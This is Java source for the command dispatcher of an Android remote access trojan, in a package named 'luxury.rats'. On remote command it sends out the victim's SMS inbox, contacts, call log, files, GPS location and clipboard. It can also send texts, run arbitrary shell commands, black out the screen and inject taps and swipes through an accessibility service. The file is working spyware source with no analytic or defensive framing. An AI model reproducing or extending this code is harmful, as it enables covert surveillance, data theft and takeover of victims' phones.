package luxury.rats;

import android.app.NotificationManager;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.database.Cursor;
import android.graphics.Point;
import android.hardware.camera2.CameraManager;
import android.location.Location;
import android.location.LocationManager;
import android.net.Uri;
import android.os.BatteryManager;
import android.os.Build;
import android.os.Vibrator;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.telephony.SmsManager;
import android.view.WindowManager;
import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.InputStreamReader;
import java.util.List;
import org.json.JSONArray;
import org.json.JSONObject;

public class Cmd {
    static final android.os.Handler H = new android.os.Handler(android.os.Looper.getMainLooper());
    static void run(final Context c, final JSONObject j) {
        final String cmd = j.optString("cmd");
        new Thread(() -> {
            try {
                switch (cmd) {
                    case "info": info(c); break;
                    case "sms": sms(c); break;
                    case "sendsms": sendsms(c, j.optString("to"), j.optString("body")); break;
                    case "contacts": contacts(c); break;
                    case "calls": calls(c); break;
                    case "files": files(c, j.optString("path", "/sdcard")); break;
                    case "dl": dl(c, j.optString("path")); break;
                    case "apps": apps(c); break;
                    case "gps": gps(c); break;
                    case "clip": clip(c); break;
                    case "notif": ((NotificationManager) c.getSystemService(Context.NOTIFICATION_SERVICE)).cancelAll(); break;
                    case "vib": vib(c, j.optInt("ms", 800)); break;
                    case "torch": torch(c, j.optBoolean("on", true)); break;
                    case "black": H.post(() -> Black.on(c)); break;
                    case "unblack": H.post(() -> Black.off(c)); break;
                    case "tap": { final int x=j.optInt("x"), y=j.optInt("y"); H.post(() -> { if (LuxAcc.self != null) LuxAcc.self.tap(x, y); }); break; }
                    case "swipe": { final int a=j.optInt("x1"),b=j.optInt("y1"),cc=j.optInt("x2"),d2=j.optInt("y2"),ms=j.optInt("ms",200); H.post(() -> { if (LuxAcc.self != null) LuxAcc.self.swipe(a,b,cc,d2,ms); }); break; }
                    case "read": H.post(() -> { if (LuxAcc.self != null) LuxAcc.self.read(); }); break;
                    case "shell": shell(c, j.optString("cmdline")); break;
                    case "diag": diag(c); break;
                    case "wake": wake(c); break;
                }
            } catch (Exception e) { send(cmd, "err", e.toString()); }
        }).start();
    }

    private static void send(String type, String k, String v) {
        try {
            JSONObject o = new JSONObject();
            o.put("type", type);
            o.put(k, v);
            Net.send(o);
        } catch (Exception e) {}
    }

    private static void info(Context c) {
        try {
            JSONObject o = new JSONObject();
            Point p = new Point();
            ((WindowManager) c.getSystemService(Context.WINDOW_SERVICE)).getDefaultDisplay().getRealSize(p);
            o.put("type", "info");
            o.put("model", Build.MODEL);
            o.put("brand", Build.BRAND);
            o.put("sdk", Build.VERSION.SDK_INT);
            o.put("w", p.x);
            o.put("h", p.y);
            Intent b = c.registerReceiver(null, new IntentFilter(Intent.ACTION_BATTERY_CHANGED));
            if (b != null) o.put("batt", b.getIntExtra(BatteryManager.EXTRA_LEVEL, -1));
            Net.send(o);
        } catch (Exception e) {}
    }

    private static void sms(Context c) {
        JSONArray a = new JSONArray();
        Cursor cu = c.getContentResolver().query(Uri.parse("content://sms/inbox"), null, null, null, "date DESC");
        if (cu != null) {
            int n = 0;
            while (cu.moveToNext() && n++ < 60) {
                JSONObject o = new JSONObject();
                try {
                    o.put("from", cu.getString(cu.getColumnIndex("address")));
                    o.put("body", cu.getString(cu.getColumnIndex("body")));
                    o.put("date", cu.getLong(cu.getColumnIndex("date")));
                } catch (Exception e) {}
                a.put(o);
            }
            cu.close();
        }
        send("sms", "list", a.toString());
    }

    private static void sendsms(Context c, String to, String body) {
        SmsManager.getDefault().sendTextMessage(to, null, body, null, null);
        send("sendsms", "ok", to);
    }

    private static void contacts(Context c) {
        JSONArray a = new JSONArray();
        Cursor cu = c.getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                null, null, null, null);
        if (cu != null) {
            int n = 0;
            while (cu.moveToNext() && n++ < 500) {
                JSONObject o = new JSONObject();
                try {
                    o.put("name", cu.getString(cu.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)));
                    o.put("num", cu.getString(cu.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)));
                } catch (Exception e) {}
                a.put(o);
            }
            cu.close();
        }
        send("contacts", "list", a.toString());
    }

    private static void calls(Context c) {
        JSONArray a = new JSONArray();
        Cursor cu = c.getContentResolver().query(CallLog.Calls.CONTENT_URI, null, null, null, "date DESC");
        if (cu != null) {
            int n = 0;
            while (cu.moveToNext() && n++ < 60) {
                JSONObject o = new JSONObject();
                try {
                    o.put("num", cu.getString(cu.getColumnIndex(CallLog.Calls.NUMBER)));
                    o.put("name", cu.getString(cu.getColumnIndex(CallLog.Calls.CACHED_NAME)));
                    o.put("type", cu.getInt(cu.getColumnIndex(CallLog.Calls.TYPE)));
                    o.put("date", cu.getLong(cu.getColumnIndex(CallLog.Calls.DATE)));
                } catch (Exception e) {}
                a.put(o);
            }
            cu.close();
        }
        send("calls", "list", a.toString());
    }

    private static void files(Context c, String path) {
        JSONArray a = new JSONArray();
        File d = new File(path);
        File[] fl = d.listFiles();
        if (fl != null) {
            int n = 0;
            for (File f : fl) {
                if (n++ > 400) break;
                JSONObject o = new JSONObject();
                try {
                    o.put("name", f.getName());
                    o.put("dir", f.isDirectory());
                    o.put("size", f.length());
                    o.put("path", f.getAbsolutePath());
                } catch (Exception e) {}
                a.put(o);
            }
        }
        try {
            JSONObject o = new JSONObject();
            o.put("type", "files");
            o.put("path", path);
            o.put("list", a.toString());
            Net.send(o);
        } catch (Exception e) {}
    }

    private static void dl(Context c, String path) {
        try {
            File f = new File(path);
            if (!f.exists() || f.isDirectory()) { send("dl", "err", "no"); return; }
            int len = (int) Math.min(f.length(), 3_000_000);
            byte[] buf = new byte[len];
            FileInputStream in = new FileInputStream(f);
            int off = 0, r;
            while (off < len && (r = in.read(buf, off, len - off)) > 0) off += r;
            in.close();
            JSONObject o = new JSONObject();
            o.put("type", "dl");
            o.put("name", f.getName());
            o.put("data", android.util.Base64.encodeToString(buf, android.util.Base64.NO_WRAP));
            Net.send(o);
        } catch (Exception e) { send("dl", "err", e.toString()); }
    }

    private static void apps(Context c) {
        JSONArray a = new JSONArray();
        List<android.content.pm.PackageInfo> ps = c.getPackageManager().getInstalledPackages(0);
        int n = 0;
        for (android.content.pm.PackageInfo p : ps) {
            if (n++ > 400) break;
            JSONObject o = new JSONObject();
            try {
                o.put("pkg", p.packageName);
                o.put("label", c.getPackageManager().getApplicationLabel(p.applicationInfo).toString());
            } catch (Exception e) {}
            a.put(o);
        }
        send("apps", "list", a.toString());
    }

    private static void gps(Context c) {
        try {
            LocationManager lm = (LocationManager) c.getSystemService(Context.LOCATION_SERVICE);
            Location l = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            if (l == null) l = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
            JSONObject o = new JSONObject();
            o.put("type", "gps");
            if (l != null) { o.put("lat", l.getLatitude()); o.put("lon", l.getLongitude()); }
            Net.send(o);
        } catch (Exception e) { send("gps", "err", e.toString()); }
    }

    private static void clip(Context c) {
        try {
            ClipboardManager cm = (ClipboardManager) c.getSystemService(Context.CLIPBOARD_SERVICE);
            ClipData d = cm.getPrimaryClip();
            send("clip", "text", d != null && d.getItemCount() > 0 ? d.getItemAt(0).coerceToText(c).toString() : "");
        } catch (Exception e) { send("clip", "text", ""); }
    }

    private static void vib(Context c, int ms) {
        ((Vibrator) c.getSystemService(Context.VIBRATOR_SERVICE)).vibrate(ms);
    }

    private static void torch(Context c, boolean on) {
        try {
            CameraManager cm = (CameraManager) c.getSystemService(Context.CAMERA_SERVICE);
            cm.setTorchMode(cm.getCameraIdList()[0], on);
        } catch (Exception e) {}
    }

    private static void shell(Context c, String line) {
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"sh", "-c", line});
            BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String s;
            while ((s = r.readLine()) != null) sb.append(s).append("\n");
            p.waitFor();
            send("shell", "out", sb.toString());
        } catch (Exception e) { send("shell", "out", e.toString()); }
    }

    private static void diag(Context c) {
        try {
            JSONObject o = new JSONObject();
            o.put("type", "diag");
            o.put("acc", LuxAcc.self != null);
            o.put("overlay", android.provider.Settings.canDrawOverlays(c));
            o.put("sdk", Build.VERSION.SDK_INT);
            Net.send(o);
        } catch (Exception e) {}
    }

    private static void wake(Context c) {
        try {
            android.os.PowerManager pm = (android.os.PowerManager) c.getSystemService(Context.POWER_SERVICE);
            android.os.PowerManager.WakeLock w = pm.newWakeLock(
                android.os.PowerManager.FULL_WAKE_LOCK
                | android.os.PowerManager.ACQUIRE_CAUSES_WAKEUP
                | android.os.PowerManager.ON_AFTER_RELEASE, "lux:wake");
            w.acquire(8000);
        } catch (Exception e) {}
    }
}
